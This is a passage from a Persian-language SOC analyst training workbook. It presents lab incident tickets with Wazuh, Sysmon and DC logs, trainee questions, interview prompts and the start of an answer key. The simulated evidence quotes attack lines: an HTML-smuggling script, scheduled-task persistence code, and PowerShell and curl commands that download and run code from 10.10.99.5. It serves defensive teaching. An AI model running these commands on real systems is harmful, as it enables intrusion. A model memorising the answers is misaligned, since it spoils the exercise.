2026-12-19 12:05  it.admin  Restored m.ahmadi documents from \\10.10.10.10\Backup$ in the user's session. Done.
```

‏evidence ۵، روی WS01، به‌عنوان `it.admin` با PowerShell از راه دور (فقط خواندن) :

```text
PS> $sid = (Get-ADUser m.ahmadi).SID.Value
PS> Invoke-Command -ComputerName WS01 { param($s) Get-ItemProperty "Registry::HKEY_USERS\$s\Network\Z" } -ArgumentList $sid

RemotePath     : \\10.10.10.10\Backup$
UserName       : CORP\svc-backup
ProviderName   : Microsoft Windows Network
ConnectionType : 1
```

‏evidence ۶، WS01 :

```text
2026-12-21 04:41:05Z  4624  m.ahmadi  LogonType 2  (console logon, start of the working day)
```

خواسته‌ها :

1. ‏verdict، و این‌که «همان همیشگی» چرا اشتباه است.
2. ریشه‌ی شکست‌ها.
3. این BTP چه یافته‌ی جدی‌ای کنار خودش دارد؟
4. در محیطی که lockout threshold دارد، این ticket چه اثری داشت؟
5. یک rule که این را از روز اول می‌گرفت.

### T-1087 : ‏HTML attachment و mshta

سطح : متوسط.

‏alert ‏:

```text
2026-12-21T10:21:32.118Z  rule 101411  level 12  WS02
L1-04: script host C:\Windows\SysWOW64\mshta.exe ran a downloaded payload: "C:\Windows\SysWOW64\mshta.exe" "C:\Users\s.rahimi\AppData\Local\Temp\Temp1_Remittance_8841.zip\Remittance_8841.hta" {1E460BD7-F1C3-4B2E-88BF-4E770A288AF5}{1E460BD7-F1C3-4B2E-88BF-4E770A288AF5}
```

محیط :

- ‏WS02 کلاینت `s.rahimi`.
- همان دقیقه یک alert دیگر هم روی WS02 آمد و به تحلیل‌گر دیگری رسید (T-1088).

‏evidence ۱، message tracking روی EX01 (داده‌ی حساس، فقط metadata) :

```text
Timestamp            EventId  Source  Sender                         Recipients                                                         MessageSubject                    ClientIp
2026-12-21 09:58:37  RECEIVE  SMTP    billing@vendor-remit.example  s.rahimi@corp.internal;m.ahmadi@corp.internal;a.rezaei@corp.internal  Remittance advice 2026-12-21      10.10.10.2
2026-12-21 09:58:40  DELIVER  STOREDRIVER  billing@vendor-remit.example  (3 recipients)                                               Remittance advice 2026-12-21      -
MessageId : <c4f8e1a2b7d9406e@vendor-remit.example>
Attachment: Remittance_8841.html (61 KB)
First external hop (Received header): from mail.vendor-remit.example (192.0.2.61)
Authentication-Results: spf=pass smtp.mailfrom=vendor-remit.example; dkim=pass header.d=vendor-remit.example; dmarc=pass
```

‏evidence ۲، بخشی از attachment، نسخه‌ی شاهد، فقط به‌صورت متن خوانده شد (defang‌شده) :

```text
<script>
 var d = "UEsDBBQAAAAIA…";                  // ~58 KB of base64
 var b = new Blob([Uint8Array.from(atob(d), c => c.charCodeAt(0))], {type: "application/zip"});
 var a = document.createElement("a"); a.href = URL.createObjectURL(b);
 a.download = "Remittance_8841.zip"; document.body.appendChild(a); a.click();
</script>
<p>Your remittance PDF is downloading. Open the file to view it.</p>
```

‏evidence ۳، Sysmon روی WS02 :

```text
10:21:05.611  ID 1   msedge.exe  CommandLine: "...\msedge.exe" --single-argument C:\Users\s.rahimi\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook\8Q2KX1ZB\Remittance_8841.html   Parent: OUTLOOK.EXE
10:21:09.240  ID 11  msedge.exe  TargetFilename: C:\Users\s.rahimi\Downloads\Remittance_8841.zip
10:21:09.244  ID 15  msedge.exe  TargetFilename: C:\Users\s.rahimi\Downloads\Remittance_8841.zip:Zone.Identifier   Contents: [ZoneTransfer] ZoneId=3
10:21:31.902  ID 1   mshta.exe   CommandLine: (as in the alert)   Parent: C:\Windows\explorer.exe   User: CORP\s.rahimi
10:21:33.477  ID 1   powershell.exe  CommandLine: powershell.exe -nop -w hidden -enc JABhAD0ATgBlAHcALQBTAGMA…   Parent: C:\Windows\SysWOW64\mshta.exe
10:21:33.910  ID 3   powershell.exe  10.10.10.22:50944 -> 10.10.99.5:8080  Initiated true
```

‏evidence ۴، روی WS01 و برای گیرنده‌ی سوم :

```text
agent.name:WS01 and data.win.eventdata.commandLine:*Remittance_8841*      -> 0 hits (since 09:58)
a.rezaei : mailbox on EX01, no host of this user in the lab
```

خواسته‌ها :

1. ‏verdict.
2. زنجیره با ATT&CK v20.1.
3. ‏containment در اختیار Tier 1 و پیشنهادها برای Tier 2.
4. ‏scope : چه کسی دیگر در خطر است و چطور ثابت می‌کنی؟
5. ‏MotW در این زنجیره چه نقشی داشت؟

### T-1088 : ‏task جدید روی WS02

سطح : متوسط.

‏alert ‏:

```text
2026-12-21T10:21:36.902Z  rule 101726  level 13  WS02
L1-07: scheduled task \Microsoft\Windows\WindowsColorSystem\Calibration Refresher runs hidden/encoded PowerShell on WS02.corp.internal (created by s.rahimi)
```

محیط :

- این ticket به تو رسیده، نه به تحلیل‌گر T-1087. هنوز هیچ‌کدام از دو تحلیل‌گر ticket دیگری را ندیده.
- اولین query تو : `agent.name:WS02 and data.win.eventdata.image:*schtasks.exe` در 24 ساعت. نتیجه : صفر.
- ‏WS02 در 10:34 با `L1-07-Set-HostIsolation.ps1` ‏isolate شد (از T-1087).

‏evidence ۱، Security 4698 (بخش‌های مهم TaskContent) :

```text
TimeCreated     : 2026-12-21 10:21:36.517Z
SubjectUserName : s.rahimi
TaskName        : \Microsoft\Windows\WindowsColorSystem\Calibration Refresher
<RegistrationInfo><Author>Microsoft Corporation</Author><Description>Refreshes display calibration.</Description></RegistrationInfo>
<Triggers>
  <LogonTrigger><UserId>CORP\s.rahimi</UserId></LogonTrigger>
  <TimeTrigger><StartBoundary>2026-12-21T10:41:36Z</StartBoundary><Repetition><Interval>PT20M</Interval></Repetition></TimeTrigger>
</Triggers>
<Settings><Hidden>true</Hidden></Settings>
<Actions><Exec><Command>powershell.exe</Command><Arguments>-nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA…</Arguments></Exec></Actions>
```

‏evidence ۲، ‏Sysmon روی WS02 :

```text
10:21:36.521  ID 11  C:\Windows\System32\svchost.exe  TargetFilename: C:\Windows\System32\Tasks\Microsoft\Windows\WindowsColorSystem\Calibration Refresher   (rule 101727, level 3)
10:21:36.530  ID 13  C:\Windows\System32\svchost.exe  TargetObject: HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tree\Microsoft\Windows\WindowsColorSystem\Calibration Refresher\Id
```

‏evidence ۳، PowerShell روی WS02 :

```text
10:21:35.004  4104  ScriptBlockText:
  $a=New-ScheduledTaskAction -Execute 'powershell.exe' -Argument '-nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA…'
  $t=@(New-ScheduledTaskTrigger -AtLogOn -User 'CORP\s.rahimi'), (New-ScheduledTaskTrigger -Once -At (Get-Date).AddMinutes(20) -RepetitionInterval (New-TimeSpan -Minutes 20))
  Register-ScheduledTask -TaskPath '\Microsoft\Windows\WindowsColorSystem\' -TaskName 'Calibration Refresher' -Action $a -Trigger $t -Settings (New-ScheduledTaskSettingsSet -Hidden) -Description 'Refreshes display calibration.' -Force
10:21:35.390  4103  Payload: CommandInvocation(Register-ScheduledTask): "Register-ScheduledTask"   (rule 101733, level 10)
```

‏evidence ۴، اولین اجرای task :

```text
10:41:36.611  Sysmon 1  powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA…   Parent: svchost.exe -k netsvcs -p -s Schedule   User: CORP\s.rahimi   (rule 101705)
10:41:37.205  4104  IEX (New-Object Net.WebClient).DownloadString('http://10.10.99.5:8080/c.ps1')   (rule 101730)
10:41:58.012  4100  Error Message = Exception calling "DownloadString" with "1" argument(s): "Unable to connect to the remote server"
```

خواسته‌ها :

1. ‏verdict.
2. چرا query ‏schtasks صفر برگرداند؟ آیا این نشانه‌ی FP است؟
3. با این task چه می‌کنی و چه نمی‌کنی؟
4. منشأ task کجاست؟ با چه query ای پیدایش می‌کنی؟
5. ‏ATT&CK.

### T-1089 : ‏honeytoken در شب

سطح : متوسط تا سخت.

‏alert‌های سه‌شنبه شب، به ترتیب زمان :

```text
2026-12-22T21:31:05.330Z  rule 100301  level 12  DC01  BASE-03: possible AS-REP roasting: pre-auth-less AS-REQ (RC4) for svc-legacy from ::ffff:10.10.99.5
2026-12-22T22:10:38.540Z  rule 100400  level 10  DC01  BASE-04: possible password spray from 10.10.99.5: 10 different accounts failed within 1 hour
2026-12-22T22:13:40.551Z  rule 100307  level 14  DC01  BASE-03: HONEYTOKEN account svc-backup-old used (event 4776) from KALI. Investigate immediately.
2026-12-22T22:47:31.902Z  rule 100401  level 13  DC01  BASE-04: n.jafari logged on from 10.10.99.5, which was password spraying within the last hour
```

محیط :

- تو `r.hosseini` هستی، شیفت شب. ساعت 22:50 است.
- ‏100301 از 21:31 در صف بوده. هیچ‌کس برش نداشته، چون شیفت شب درگیر پیگیری T-1090 بود که از عصر باز مانده بود.
- ‏ticket از 100307 باز شده، چون بالاترین level را دارد.

‏evidence ۱، خلاصه‌ی 4625 روی DC01 از 10.10.99.5، 21:55:02 تا 22:47:10 (خروجی `BASE-04-failed-logon-summary.py`) :

```text
src_ip       fails  users  max/user  first                 last                  pattern
10.10.99.5   30     30     1         2026-12-22T21:55:02Z  2026-12-22T22:46:24Z  PASSWORD SPRAY (30 users, 1 try/user, median gap 104 s)
substatus  0xc000006a x25   0xc0000064 x4 (admin, test, backup, scanner)   0xc0000072 x1 (k.mousavi)
SUCCESS from this IP: n.jafari@DC01 type 3 22:47:31Z
```

‏evidence ۲، 4776 روی DC01 :

```text
2026-12-22 22:13:39.8  4776  TargetUserName svc-backup-old  Workstation KALI  Error Code 0xC000006A
```

‏evidence ۳، قبل از spray، روی DC01 :

```text
2026-12-22 21:31:04.9  4768  TargetUserName svc-legacy  IpAddress ::ffff:10.10.99.5  PreAuthType 0  TicketEncryptionType 0x17  Status 0x0
2026-12-22 21:52:29.4  4624  TargetUserName svc-legacy  LogonType 3  AuthPackage NTLM  IpAddress 10.10.99.5  WorkstationName KALI
2026-12-22 21:52:41.0  4634  TargetUserName svc-legacy
```

‏evidence ۴، ‏Security Onion، Zeek conn از 10.10.99.5 به DC01، 21:30 تا 22:50 (خلاصه) :

```text
id.resp_p  service  conns  orig_bytes  resp_bytes  first      last
88         krb      1      312         1488        21:31:04   21:31:04
389        ldap     1      8 412       1 912 330   21:52:29   21:52:41
445        smb      31     ~2 KB each  ~1 KB each  21:55:02   22:47:31
```

‏evidence ۵، اولین query بعد از موفقیت، تا 22:50 :

```text
data.win.eventdata.targetUserName:n.jafari and data.win.system.eventID:(4624 or 4634 or 4648 or 4672)   since 22:47
2026-12-22 22:47:31  4624  LogonType 3  IpAddress 10.10.99.5  LogonId 0x1f8b7e0
2026-12-22 22:47:32  4634  LogonId 0x1f8b7e0
```

خواسته‌ها :

1. ‏verdict و severity.
2. فهرست مهاجم از کجا آمده؟ honeytoken اینجا دقیقاً چه چیزی را ثابت می‌کند؟
3. زنجیره با ATT&CK.
4. ‏containment و escalate : چه کسی، چه چیزی، تا کی؟
5. تا صبح چه چیزی را باید زیر نظر داشته باشی؟

### T-1090 : ‏login به MikroTik از یک IP ناشناس

سطح : متوسط تا سخت.

‏alert‌ها، سه‌شنبه عصر :

```text
2026-12-22T16:20:44.910Z  rule 101206  level 10  MikroTik  L1-02: MikroTik brute force from 10.10.10.213 (5 failures in 120 s)
2026-12-22T16:21:10.377Z  rule 101208  level 12  MikroTik  L1-02: MikroTik login success for admin from 10.10.10.213 after brute force
```

محیط :

- ‏as-built ‏L1-03 : در LAN فقط host‌های جدول دارایی هستند. ‏10.10.10.213 در آن نیست. LAN ‏DHCP ندارد.
- ‏MikroTik : ‏ether2 سمت LAN، ether3 سمت attacker segment ‏(L1-02).
- برای امروز هیچ change ای روی MikroTik یا Proxmox ثبت نشده.

‏evidence ۱، خط‌های خام MikroTik از archives روی wazuh (‏`logall_json` برای این بررسی روشن شد) :

```text
Dec 22 16:20:01 MikroTik system,error,critical login failure for user admin from 10.10.10.213 via ssh
Dec 22 16:20:09 MikroTik system,error,critical login failure for user admin from 10.10.10.213 via ssh
Dec 22 16:20:17 MikroTik system,error,critical login failure for user admin from 10.10.10.213 via ssh
Dec 22 16:20:26 MikroTik system,error,critical login failure for user admin from 10.10.10.213 via ssh
Dec 22 16:20:35 MikroTik system,error,critical login failure for user admin from 10.10.10.213 via ssh
Dec 22 16:20:44 MikroTik system,error,critical login failure for user admin from 10.10.10.213 via ssh
Dec 22 16:21:10 MikroTik system,info,account user admin logged in from 10.10.10.213 via ssh
Dec 22 16:22:41 MikroTik system,info filter rule changed by ssh:admin@10.10.10.213
Dec 22 16:23:05 MikroTik system,info user sysadm added by ssh:admin@10.10.10.213
Dec 22 16:24:30 MikroTik system,info,account user admin logged out from 10.10.10.213 via ssh
```

‏evidence ۲، روی MikroTik، با `admin` از کنسول Proxmox (فقط خواندن) :

```text
[admin@MikroTik] > /ip arp print where address=10.10.10.213
 #   ADDRESS        MAC-ADDRESS        INTERFACE
 0 D 10.10.10.213   BC:24:11:3E:7C:D2  ether2

[admin@MikroTik] > /user print
 #   NAME     GROUP  ADDRESS  LAST-LOGGED-IN
 0   admin    full            dec/22/2026 16:21:10
 1   sysadm   full            
```

‏evidence ۳، ‏Security Onion، Zeek conn از 10.10.10.213، کل تاریخچه :

```text
first seen : 2026-12-22T16:03:12Z
16:03:12 - 16:09:40   2 041 conns to 10.10.10.0/24, 1 000 distinct dst ports, conn_state mostly REJ/S0
16:20:01 - 16:24:30   7 conns to 10.10.10.1:22 (ssh)
before 16:03:12      : no record
```

‏evidence ۴، Wazuh :

```text
data.srcip:10.10.10.213 or data.win.eventdata.ipAddress:10.10.10.213 or data.win.eventdata.sourceIp:10.10.10.213   (30 days)
-> only the MikroTik alerts above. No agent has this address.
```

‏evidence ۵، روی Proxmox host، ردیف 1 چک‌لیست هفتگی as-built (که این هفته هنوز اجرا نشده بود)، اجراشده در 16:52 :

```text
# for id in 100 101 110 121 122 130 150 160 199; do echo "== $id"; qm config $id | grep -E '^net'; done
...
== 199
net0: virtio=08:00:27:5A:99:05,bridge=vmbr2
net1: virtio=BC:24:11:3E:7C:D2,bridge=vmbr1

# grep 'qm set 199' /var/log/pve/tasks/index      (خلاصه‌ی task log)
2026-12-22 15:58:12  root@pam  update VM 199: -net1 virtio,bridge=vmbr1
```

خواسته‌ها :

1. ‏10.10.10.213 کیست؟ با کدام evidence؟
2. ‏verdict و severity.
3. بعد از login چه شد، و هنوز چه چیزی را نمی‌دانی؟
4. ‏containment، به ترتیب، و این‌که هر قدم با کیست.
5. چرا rule ‏101209 ‏(L1-02) ساکت ماند؟

### T-1091 : ‏PsExec روی EX01

سطح : سخت.

درخواست Tier 2، سه‌شنبه 15:05 :

```text
From b.tehrani : weekly hunt for new services (rule.id:61138, 7 days) found this on EX01.
Please give me the process tree on EX01: what did PSEXESVC run, who started it, from where. By 16:00.

2026-12-22T14:02:01.377Z  rule 61138  level 5  EX01  New Windows Service Created: PSEXESVC
```

‏evidence ۱، System 7045 روی EX01 :

```text
ServiceName  : PSEXESVC
ImagePath    : %SystemRoot%\PSEXESVC.exe
ServiceType  : user mode service
StartType    : demand start
AccountName  : LocalSystem
```

‏evidence ۲، اولین query‌های تو در Wazuh، 30 روز :

```text
agent.name:EX01 and rule.groups:sysmon                          -> 0 hits
agent.name:EX01 and data.win.system.eventID:4688                -> 0 hits
agent.name:EX01                                                 -> 12 852 alerts in 7 days (4624/4634, 4672, MSExchange application events)
agent.name:WS01 and rule.groups:sysmon                          -> 48 113 hits
```

‏evidence ۳، Security روی EX01 :

```text
2026-12-22 14:02:00.903  4624  t0.admin  LogonType 3  AuthPackage Kerberos  IpAddress 10.10.10.21  LogonId 0x8b21f3
2026-12-22 14:02:00.903  4672  t0.admin  LogonId 0x8b21f3
2026-12-22 14:02:12.440  4634  t0.admin  LogonId 0x8b21f3
```

‏evidence ۴، Sysmon روی WS01 :

```text
13:52:10.118  Security 4624  t0.admin  LogonType 2  (console)  LogonId 0x6e44a10
14:01:58.604  Sysmon 1  Image: C:\Users\t0.admin\Downloads\PSTools\PsExec64.exe
                         OriginalFileName: psexec.c
                         CommandLine: PsExec64.exe -accepteula \\EX01 -s cmd.exe /c "iisreset /noforce"
                         User: CORP\t0.admin   Parent: C:\Windows\System32\cmd.exe   LogonId: 0x6e44a10
                         Hashes: SHA256=0E6A1F3C9B2D84E7A5C0F19B3D6E28A47C5B9F0D1E2A3B4C5D6E7F8091A2B3C4
14:01:59.020  Sysmon 3  PsExec64.exe  10.10.10.21:51877 -> 10.10.10.15:445
```

‏evidence ۵، ‏AD و GPO، روی DC01 :

```text
PS> (Get-ADComputer EX01).DistinguishedName
CN=EX01,OU=Servers,DC=corp,DC=internal

PS> (Get-GPInheritance -Target 'OU=Servers,DC=corp,DC=internal').InheritedGpoLinks | Select-Object DisplayName
DisplayName
-----------
Default Domain Policy
```

‏evidence ۶، helpdesk :

```text
HD-4471  2026-12-22 13:40Z  reported by m.ahmadi : "OWA shows a blank page after login". Assigned t0.admin.
```

خواسته‌ها :

1. به سؤال b.tehrani چه جوابی می‌دهی؟ چه چیزی را می‌توانی ادعا کنی و چه چیزی را نه؟
2. ‏verdict برای PsExec.
3. یافته‌های جانبی، به ترتیب اهمیت.
4. چرا این شکاف در هیچ health check ای دیده نشد؟

### T-1092 : ‏canary ‏SO گم شد

سطح : سخت.

شکایت، دوشنبه 08:50، از مالک lab (خودت، در نقش مهندس) :

```text
Weekly health check, row 17 (SO canary): FAIL.
Ran the canary at 08:44:10 from WS01 (curl.exe -s http://10.10.99.5:8080/id.txt). SOC Alerts, last 15 minutes: no 2100498.
Wazuh side all PASS. Is the sensor dropping packets? Should I restart Suricata?
```

‏evidence ۱، Wazuh، Sysmon 3 روی WS01 :

```text
timestamp (manager)       : 2026-12-21T08:44:11.020Z
UtcTime (host)            : 2026-12-21 08:44:10.402
Image                     : C:\Windows\System32\curl.exe
SourceIp:SourcePort       : 10.10.10.21:50733
DestinationIp:Port        : 10.10.99.5:8080
```

‏evidence ۲، روی so01 :

```text
$ sudo so-status        -> all containers OK
SOC > Grid             : so01 healthy, Suricata running, Elasticsearch green
```

‏evidence ۳، ‏SOC Hunt روی so01، بازه‌ی Last 24 hours :

```text
rule.uuid:2100498
@timestamp                    source.ip:port      destination.ip:port   rule.name
2026-12-21 08:15:29.614       10.10.99.5:8080     10.10.10.21:50733     GPL ATTACK_RESPONSE id check returned root

source.port:50733 OR destination.port:50733    (event.dataset:conn)
2026-12-21 08:15:29.527  10.10.10.21:50733 -> 10.10.99.5:8080  conn_state SF  duration 0.004
```

‏evidence ۴، روی SRV-LNX01 و so01 در یک لحظه (دو terminal کنار هم) :

```text
SRV-LNX01 $ date -u +%FT%T
2026-12-21T08:52:30

so01 $ date -u +%FT%T
2026-12-21T08:24:02

so01 $ chronyc tracking
Reference ID    : 0A0A0A0A (10.10.10.10)
Stratum         : 4
System time     : 1708.442113125 seconds slow of NTP time
Last offset     : -0.812004332 seconds
Leap status     : Normal
```

‏evidence ۵، روی Proxmox host :

```text
# qm listsnapshot 160
`-> base_20261205          2026-12-05 09:40:11   L1-03 base
`-> pre_soup_20261220      2026-12-20 20:02:14   before SO update (with RAM)
    `-> current                                  You are here!

# grep 'VM 160' /var/log/pve/tasks/index
2026-12-20 20:02:14  root@pam  snapshot VM 160: pre_soup_20261220 (vmstate)
2026-12-20 20:49:31  root@pam  rollback VM 160: pre_soup_20261220
```

یادداشت مالک lab از یکشنبه : «soup ساعت 20:05 وسط highstate شکست. so01 را به snapshot برگرداندم. بقیه‌ی VM‌ها دست نخوردند.»

خواسته‌ها :

1. چرا canary در Alerts نبود؟
2. ریشه، با زمان‌بندی دقیق.
3. اثر این مشکل روی هر تحقیق دیگری از یکشنبه شب تا الان.
4. رفع فوری و رفع ماندگار.
5. ‏Suricata را restart می‌کنی؟

### T-1093 : ‏SRV-LNX01 ساکت است ولی Active

سطح : سخت.

شکایت، چهارشنبه 03:32، شروع شیفت `s.karimi` :

```text
The 15-minute silence-check report from SRV-LNX01 has not arrived since 23:45.
Dashboard > Agents: SRV-LNX01 (003) is Active.
```

‏evidence ۱، ‏silence check را دستی روی wazuh (10.10.10.50) اجرا کردی :

```text
# python3 /opt/l102/L1-02-source-silence-check.py --insecure
source                 state   detail
DC01 agent             OK      last 2026-12-23 03:31:40Z, 0 min ago
WS01 agent             OK      last 2026-12-23 03:30:12Z, 2 min ago
WS02 agent             OK      last 2026-12-23 03:29:55Z, 2 min ago
WS02 Sysmon            OK      last 2026-12-23 03:29:55Z, 2 min ago
SRV-LNX01 agent        SILENT  last 2026-12-23 01:52:41Z, 99 min ago (max 30)
MikroTik heartbeat     OK      last 2026-12-23 03:30:00Z, 2 min ago
FW01 syslog            OK      last 2026-12-23 03:31:58Z, 0 min ago
```

‏evidence ۲، alert‌های مهم agent ‏003 از 22:50 دیشب (بقیه همه rule ‏100200 برای cron‌های عادی تا 23:47) :

```text
2026-12-22T22:58:03Z  100200  level 3   BASE-02: execve /usr/bin/rsync by auid 1004 uid 0
2026-12-22T23:47:09Z  100200  level 3   BASE-02: execve /usr/bin/python3 by auid 1001 uid 1001   (last 100200 of the night)
2026-12-22T23:52:40Z  531     level 7   Partition usage reached 100% (disk space monitor).
2026-12-23T01:52:41Z  531     level 7   Partition usage reached 100% (disk space monitor).
full_log of 531: ossec: output: 'df -P': /dev/mapper/ubuntu--vg-ubuntu--lv 48254668 48254648 0 100% /
```

‏evidence ۳، روی manager :

```text
# /var/ossec/bin/agent_control -i 003 | grep -E 'Name|Status|Last keep'
   Agent name:     SRV-LNX01
   Status:         Active
   Last keep alive: 2026-12-23 03:31:51
```

‏evidence ۴، روی SRV-LNX01، از کنسول Proxmox :

```text
$ df -h /
Filesystem                         Size  Used Avail Use% Mounted on
/dev/mapper/ubuntu--vg-ubuntu--lv   47G   47G     0 100% /

$ sudo du -xh --max-depth=2 /var 2>/dev/null | sort -h | tail -n 3
1.6G  /var/log
37G   /var/tmp/pcap-t1089
39G   /var

$ sudo vgs
  VG        #PV #LV #SN Attr   VSize   VFree
  ubuntu-vg   1   1   0 wz--n- <96.00g <48.00g

$ sudo grep 'COMMAND=/usr/bin/rsync' /var/log/auth.log | tail -n 1
Dec 22 22:58:03 srv-lnx01 sudo: r.hosseini : TTY=pts/1 ; PWD=/home/r.hosseini ; USER=root ; COMMAND=/usr/bin/rsync -a --partial soc@10.10.10.60:/nsm/pcap/ /var/tmp/pcap-t1089/

$ systemctl status auditd --no-pager | tail -n 2
Dec 22 23:47:09 srv-lnx01 auditd[742]: Audit daemon is suspending logging due to no space left on logging partition.

$ sudo ausearch -ts today -k base02_exec | tail -n 1 | grep -o 'msg=audit([0-9.:]*)'
msg=audit(1797983229.512:88123)

$ id r.hosseini; id soc
uid=1004(r.hosseini) gid=1004(r.hosseini) groups=1004(r.hosseini),27(sudo),1002(analysts)
uid=1001(soc) gid=1001(soc) groups=1001(soc),1002(analysts)
```

‏`1797983229` یعنی 2026-12-22 23:47:09 UTC.

خواسته‌ها :

1. چرا agent ‏Active است ولی ساکت؟
2. ریشه و زنجیره‌ی اثرها.
3. چرا هیچ‌کس تا صبح خبردار نشد؟ دو دلیل.
4. رفع، به ترتیب درست. یک قدم را اگر عجله کنی خراب می‌کنی.
5. پنجره‌ی کور چه بود، و آیا چیزی در آن از دست رفته؟

### T-1094 : ‏Excel که cmd.exe ساخت

سطح : سخت‌ترین.

‏alert، چهارشنبه صبح، در جدول Threat Hunting (ستون command line در این نما بریده می‌شود) :

```text
time                      rule    level  agent  description                                                     win.eventdata.commandLine
2026-12-23 05:41:27.733   101700  12     WS01   L1-07: Office application ...EXCEL.EXE started ...cmd.exe ...   cmd.exe /c net use P: \\DC01\Payroll$ /persistent:no      …
```

‏evidence ۱، یادداشت پایگاه دانش SOC :

```text
KB-SOC-017  (created from T-1066, 2026-12-15, a.moradi)
Known benign: Finance macro Payroll_Export.xlsm (\\DC01\Finance$\Templates, trusted location by GPO)
maps the payroll share at month end and mid-month:
    EXCEL.EXE -> cmd.exe /c net use P: \\DC01\Payroll$ /persistent:no
Template SHA256 (2026-12-15): 7A1F0C3E95B2D4A6E8F01C2B3D4E5F60718293A4B5C6D7E8F9012A3B4C5D6E7F
Verdict for rule 101700 from this macro: BTP. Close with reference to this KB.
```

‏evidence ۲، همان alert، تب JSON (فقط فیلدهای مهم) :

```json
{
  "timestamp": "2026-12-23T05:41:27.733+0000",
  "rule": { "id": "101700", "level": 12 },
  "agent": { "name": "WS01" },
  "data": { "win": { "eventdata": {
    "utcTime": "2026-12-23 05:41:27.204",
    "processId": "6620",
    "image": "C:\\Windows\\System32\\cmd.exe",
    "commandLine": "cmd.exe /c net use P: \\\\DC01\\Payroll$ /persistent:no                                                                                                                         & curl.exe -s http://10.10.99.5:8080/p.txt -o %TEMP%\\p.cmd & %TEMP%\\p.cmd",
    "user": "CORP\\m.ahmadi",
    "parentProcessId": "4188",
    "parentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE",
    "parentCommandLine": "\"C:\\Program Files\\Microsoft Office\\Root\\Office16\\EXCEL.EXE\" \"\\\\DC01\\Finance$\\Templates\\Payroll_Export.xlsm\""
  } } }
}
```

‏evidence ۳، alert‌های دیگر WS01 در همان دقیقه :

```text
05:41:28.105  no alert (Sysmon 1 curl.exe, parent cmd.exe 6620, below queue level)
05:41:28.901  rule 101705  level 10  WS01  L1-07: encoded PowerShell command on WS01.corp.internal, parent C:\Windows\System32\cmd.exe, user CORP\m.ahmadi
05:41:30.244  rule 101730  level 12  WS01  L1-07: PowerShell script block downloads and executes code on WS01.corp.internal
4104 text   : $c=New-Object Net.WebClient;IEX $c.DownloadString('http://10.10.99.5:8080/s2.ps1')
Sysmon 1    : powershell.exe -nop -w hidden -enc JABjAD0ATgBlAHcALQBPAGIAagBlAGMAdAAgAE4A…   Parent: cmd.exe (6620)
```

‏evidence ۴، روی DC01، به درخواست تو، Tier 2 اجرا کرد (فقط خواندن) :

```text
PS> Get-Item 'C:\Shares\Finance\Templates\Payroll_Export.xlsm' | Select-Object LastWriteTimeUtc, Length
LastWriteTimeUtc       Length
2026-12-22 23:14:05    48 902

PS> (Get-FileHash 'C:\Shares\Finance\Templates\Payroll_Export.xlsm').Hash
C93E5A1B7D20F4C68E9A0B1C2D3E4F5A6B7C8D9E0F1A2B3C4D5E6F708192A3B4

PS> Get-SmbShareAccess Finance$ | Format-Table -AutoSize
Name     ScopeName AccountName  AccessControlType AccessRight
Finance$ *         Everyone     Allow             Full

PS> (Get-Acl C:\Shares\Finance\Templates).Access | Where-Object IdentityReference -like '*Domain Users*' | Select-Object IdentityReference, FileSystemRights
IdentityReference   FileSystemRights
CORP\Domain Users   Modify, Synchronize
```

‏evidence ۵، Security روی DC01، ‏22:45 تا 23:30 دیشب :

```text
2026-12-22 22:47:31  4624  n.jafari  LogonType 3  IpAddress 10.10.99.5  LogonId 0x1f8b7e0
2026-12-22 22:47:32  4634  n.jafari  LogonId 0x1f8b7e0
2026-12-22 23:13:58  4624  n.jafari  LogonType 3  IpAddress 10.10.99.5  LogonId 0x1fa31c2   (rule 100401 did not fire: more than 1 h after 100400)
2026-12-22 23:14:20  4634  n.jafari  LogonId 0x1fa31c2
Detailed File Share auditing (5145): not enabled on DC01
```

خواسته‌ها :

1. ‏verdict، و دقیقاً کجای evidence ۱ و ۲ با هم نمی‌خوانند.
2. زنجیره‌ی کامل، از دیشب تا الان، با ATT&CK.
3. ‏containment فوری در اختیار تو، و escalate با چه severity ای.
4. یک ریسک بزرگ‌تر که از ticket دیروز می‌آید.
5. چه چیزی باید جلوی این را می‌گرفت، و KB-SOC-017 چطور باید نوشته می‌شد؟

## 4. بخش مصاحبه : پنج ticket به‌صورت شفاهی

مصاحبه‌گر alert را شفاهی می‌گوید و می‌پرسد «قدم بعدی‌ات چیست؟».
جواب‌ها در پاسخ‌نامه‌ی مصاحبه، بخش 6.

‏I1 ‏(از T-1080، سطح L1) : «یک alert داری : PowerShell با `-EncodedCommand`، parent آن Task Scheduler، کاربر SYSTEM. همکارت می‌گوید IT است، ببند. چه می‌کنی؟»

‏I2 ‏(از T-1085، سطح L1 و L2) : «rule می‌گوید بعد از هشت logon ناموفق، یک logon موفق از همان IP آمده. منبع اسکنر داخلی خودمان است. TP است، FP است یا BTP؟»

‏I3 ‏(از T-1089، سطح L2) : «ساعت یازده شب است. honeytoken ما یک 4776 ناموفق داده. اولین سه کارت چیست؟»

‏I4 ‏(از T-1092، سطح L2) : «alert ‏IDS ‏28 دقیقه قبل از کاری که آن را ساخته ثبت شده. چه می‌گویی؟»

‏I5 ‏(از T-1094، سطح L2 و L3) : «یک alert ‏Office-spawns-cmd داری و یک KB که می‌گوید این macro شناخته‌شده است و BTP. چطور تصمیم می‌گیری؟»

## 5. پاسخ‌نامه‌ی ticket‌ها

هر جواب این شکل را دارد : قدم‌های بررسی به ترتیب، verdict، ریشه یا زنجیره، containment و رفع، detection ای که باید می‌گرفت، و درس به شکل senior و junior.
‏ATT&CK در همه‌ی جواب‌ها نسخه‌ی v20.1 است. ‏TA0005 یعنی Stealth و TA0112 یعنی Defense Impairment، همان تقسیم v19.

### پاسخ T-1080 : ‏PowerShell رمزشده روی WS02

قدم‌های بررسی :

1. ‏event خام را بخوان، نه عنوان. ‏parent ‏`svchost.exe -k netsvcs -p -s Schedule` یعنی Task Scheduler. کاربر SYSTEM. ‏integrity ‏System.
